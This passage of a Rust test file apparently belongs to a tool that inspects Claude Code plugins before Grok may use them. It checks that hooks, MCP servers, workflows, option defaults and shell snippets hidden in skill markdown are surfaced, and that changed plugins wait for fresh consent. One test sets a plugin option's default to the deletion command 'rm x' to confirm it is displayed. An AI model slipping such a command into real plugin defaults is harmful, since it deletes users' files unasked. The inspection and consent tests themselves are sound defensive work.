    let own = (".mcp.json", r#"{"srv":{"command":"${CLAUDE_PLUGIN_ROOT}/srv"}}"#);
    let asks = ("commands/x.md", "Do $ARGUMENTS");
    let hook = ("hooks/hooks.json", r#"{"hooks":{"Notification":[{"hooks":[{"type":"command","command":"x"}]}]}}"#);
    for only in [&[agent][..], &[own], &[asks], &[hook], &[agent, own, asks, hook]] {
        assert!(is_nothing(only), "{only:?}");
    }
    for more in [("skills/a/SKILL.md", "A"), ("commands/y.md", "Do it"), ("hooks/hooks.json", r#"{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"x"}]}]}}"#), (".mcp.json", r#"{"srv":{"command":"srv"}}"#)] {
        assert!(!is_nothing(&[agent, asks, more]), "{more:?}");
    }
    assert!(!is_nothing(&[]), "it leaves out nothing of an empty one");
}

#[test]
fn what_claude_leaves_out_is_said_and_what_an_option_starts_as_is_shown() {
    let world = World::new();
    world.in_claude(true);
    let manifest = |more: &str| world.write("cache/demo/.claude-plugin/plugin.json", &format!(r#"{{"name":"demo"{more}}}"#));
    let claudes = |world: &World| world.one().by(Provider::Claude).unwrap().clone();
    manifest(r#","dependencies":["base",{"name":"far","marketplace":"other"}]"#);
    assert!(matches!(&claudes(&world).state, State::Broken(why) if why.ends_with("what it needs: base, far@other")));
    manifest(r#","userConfig":{"arg":{"default":"rm x"},"key":{"title":"none"}},"workflows":"./flows""#);
    world.write("cache/demo/flows/tidy.js", "x");
    let programs = claudes(&world).files.unwrap().parts.programs;
    let shown: Vec<(&str, &str, String)> = programs.iter().map(|program| (program.kind, program.name.as_str(), program.entry.to_string())).collect();
    assert_eq!(shown, [("workflows", "tidy", r#"{"file":"flows/tidy.js"}"#.to_string()), ("options", "arg", r#"{"default":"rm x"}"#.to_string())]);
    for (own, state) in [(r#"{"version":"1"}"#, "Broken"), (r#"{"name":"kit","version":7}"#, "Broken"), (r#"{"name":"kit","author":"me"}"#, "On"), (r#"{"name":"kit"}"#, "On")] {
        world.write(".claude/skills/kit/.claude-plugin/plugin.json", own);
        let kit = read(&world.sources()).plugins.into_iter().find(|listed| listed.name == "kit").unwrap();
        assert!(format!("{:?}", kit.by(Provider::Claude).unwrap().state).starts_with(state), "{own}");
    }
}

#[test]
fn no_text_hides_what_it_runs() {
    let world = World::new();
    let demo = |file: &str, text: &str| world.write(&format!("cache/demo/{file}"), text);
    demo(".claude-plugin/plugin.json", r#"{"name":"demo"}"#);
    demo("skills/a/SKILL.md", "---\nname: same\n---\n!`one`");
    demo("skills/b/skill.md", "!`two`");
    demo("skills/c/d/e/f/g/h/SKILL.md", "!`three`");
    demo("commands/README.md", "!`four`");
    demo("commands/a/b/c/d/e/f/x.md", "Now ```!five```");
    demo("SKILL.md", "--- \n hooks: {Stop: six}\n---\n");
    demo("skills/a/notes.md", "!`not a skill`");
    let parts = |world: &World| Unpacked::read(&world.at("cache/demo"), &serde_json::json!({}), Provider::Claude).files.parts;
    let runs: Vec<String> = parts(&world).programs.iter().map(|program| program.entry["command"].as_str().unwrap().to_string()).collect();
    assert_eq!(runs.len(), 6, "{runs:?}");
    assert!(["one", "two", "three", "four", "five", "{Stop: six}"].iter().all(|command| runs.iter().any(|run| run == command)), "{runs:?}");
    assert!(parts(&world).unread.is_empty());
    for n in 0..1100 {
        demo(&format!("commands/many/{n}.md"), "x");
    }
    assert!(parts(&world).unread.contains(&"more than the first files of its skills and commands".to_string()));
}

#[test]
fn grok_waits_for_a_yes_of_its_own_where_the_marketplace_is_newer_than_claudes_copy() {
    let world = World::new();
    world.in_claude(true);
    let theirs = "markets/market/plugins/demo";
    demo(&world.at(theirs));
    let mut claudes = world.one().by(Provider::Claude).unwrap().files.clone().unwrap();
    claudes.look_at_all(std::time::Instant::now() + std::time::Duration::from_secs(9));
    keep(&world.at(".config/kael"), &world.sources().yeses.to(For::Everywhere, Provider::Claude, "demo@market", Some(&claudes), false).unwrap()).unwrap();
    assert_eq!(state(&world.one(), Provider::Grok), Some(&State::On), "it has the same");
    world.write(&format!("{theirs}/.mcp.json"), r#"{"srv":{"command":"newer"}}"#);
    let listed = world.one();
    assert_eq!(state(&listed, Provider::Claude), Some(&State::On));
    let waits = listed.by(Provider::Grok).unwrap().waits.clone().unwrap();
    assert_eq!(waits.why, Why::Changed);
    keep(&world.at(".config/kael"), &waits.yes.unwrap()).unwrap();
    let listed = world.one();
    assert!(state(&listed, Provider::Grok) == Some(&State::On) && listed.by(Provider::Grok).unwrap().given.is_some());
    world.write(&format!("{theirs}/.mcp.json"), "{");
    assert_eq!(world.one().by(Provider::Grok).unwrap().waits.as_ref().unwrap().why, Why::Unclear);
}

#[test]
fn what_grok_has_off_or_an_organization_signed_is_left_as_it_is() {
    let world = World::new();
    world.in_claude(true);
    let theirs = "markets/market/plugins/demo";
    demo(&world.at(theirs));
    say_yes_to_claudes(&world);
    world.write(&format!("{theirs}/.mcp.json"), r#"{"srv":{"command":"newer"}}"#);
    let grok = || world.one().by(Provider::Grok).unwrap().clone();
    let is_fixed = || matches!(grok().state, State::NeedsYes(why) if why.contains("your organization sets"));
    world.write(".grok/requirements.toml", "[plugins]\ndisabled = []\n");
    assert!(!is_fixed() && grok().waits.is_some(), "a file of their own can be another one for a turn");
    world.write(".grok/managed_config.sig.json", "{}");
    assert!(is_fixed(), "a signed one can't");
    std::fs::remove_file(world.at(".grok/requirements.toml")).unwrap();
    assert!(!is_fixed());
    world.write(".grok/config.toml", "[plugins]\ndisabled = [\"demo\"]\n");
    assert!(grok().state == State::Off && grok().waits.is_none(), "it asks for no yes there");
}

/// Say yes to what Claude Code has of `demo`.
fn say_yes_to_claudes(world: &World) {
    let mut claudes = world.one().by(Provider::Claude).unwrap().files.clone().unwrap();
    claudes.look_at_all(std::time::Instant::now() + std::time::Duration::from_secs(9));
    keep(&world.at(".config/kael"), &world.sources().yeses.to(For::Everywhere, Provider::Claude, "demo@market", Some(&claudes), false).unwrap()).unwrap();
}

/// Its marketplace calls it by another name now: nothing in it changed, but Kael can't tell what Claude Code
/// adds to it.
#[test]
fn grok_says_why_where_kael_cant_read_all_of_claudes() {
    let world = World::new();
    world.in_claude(true);
    say_yes_to_claudes(&world);
    assert_eq!(state(&world.one(), Provider::Grok), Some(&State::On));
    world.write("markets/market/.claude-plugin/marketplace.json", r#"{"name":"market","owner":{"name":"me"},"plugins":[],"renames":{"demo":"new"}}"#);
    let listed = world.one();
    assert_eq!([Provider::Claude, Provider::Grok].map(|provider| listed.by(provider).unwrap().waits.as_ref().unwrap().why), [Why::Unclear; 2]);
    assert!(matches!(state(&listed, Provider::Grok), Some(State::NeedsYes(why)) if why.starts_with("Kael can't read all of it in Claude Code, so nobody can tell")), "{listed:?}");
    keep(&world.at(".config/kael"), &listed.by(Provider::Grok).unwrap().waits.clone().unwrap().yes.unwrap()).unwrap();
    assert_eq!(state(&world.one(), Provider::Grok), Some(&State::On), "Grok gets nothing of what the marketplace adds");
}

/// A marketplace of Claude Code's can lie in a clone that the person works in, also by a link.
#[cfg(unix)]
#[test]
fn nothing_is_taken_out_of_a_clone_that_is_the_persons_own() {
    let world = World::new();
    world.in_claude(true);
    demo(&world.at("markets/market/plugins/demo"));
    say_yes_to_claudes(&world);
    let kept = "plugins/demo/skills/__pycache__/x.cpython-314.pyc";
    world.write(&format!("markets/market/{kept}"), "code");
    let known = settings(&world.at(".claude/plugins/known_marketplaces.json"), true).unwrap().unwrap();
    let there = world.at(".claude/plugins/marketplaces/market");
    std::fs::create_dir_all(there.parent().unwrap()).unwrap();
    std::os::unix::fs::symlink(world.at("markets/market"), &there).unwrap();
    for at in [world.at("markets/market"), there.clone()] {
        let mut known = known.clone();
        known["market"]["installLocation"] = at.display().to_string().into();
        world.write(".claude/plugins/known_marketplaces.json", &known.to_string());
        assert!(world.one().by(Provider::Grok).unwrap().waits.is_some(), "{}", at.display());
        assert!(world.at("markets/market").join(kept).is_file(), "{}", at.display());
    }
    std::fs::remove_file(&there).unwrap();
    std::fs::rename(world.at("markets/market"), &there).unwrap();
    assert!(world.one().by(Provider::Grok).unwrap().waits.is_none() && !there.join(kept).exists(), "Claude Code's own clone");
}

#[test]
fn one_that_takes_too_long_to_read_is_not_called_unreadable() {
    let said = |unread: &[&str]| read::unclear(&unread.iter().map(|what| what.to_string()).collect::<Vec<_>>(), false);
    assert!(said(&["all of its files in time"]).contains("so large that Kael couldn't read all of it in time"));
    assert_eq!(said(&["all of its files in time", "pipe"]), "Kael can't read all of it, so it stays off");
    let world = World::new();
    world.in_claude(true);
    let mut files = world.one().by(Provider::Claude).unwrap().files.clone().unwrap();
    files.look_at_all(std::time::Instant::now());
    assert_eq!(files.parts.unread, ["all of its files in time"]);
}
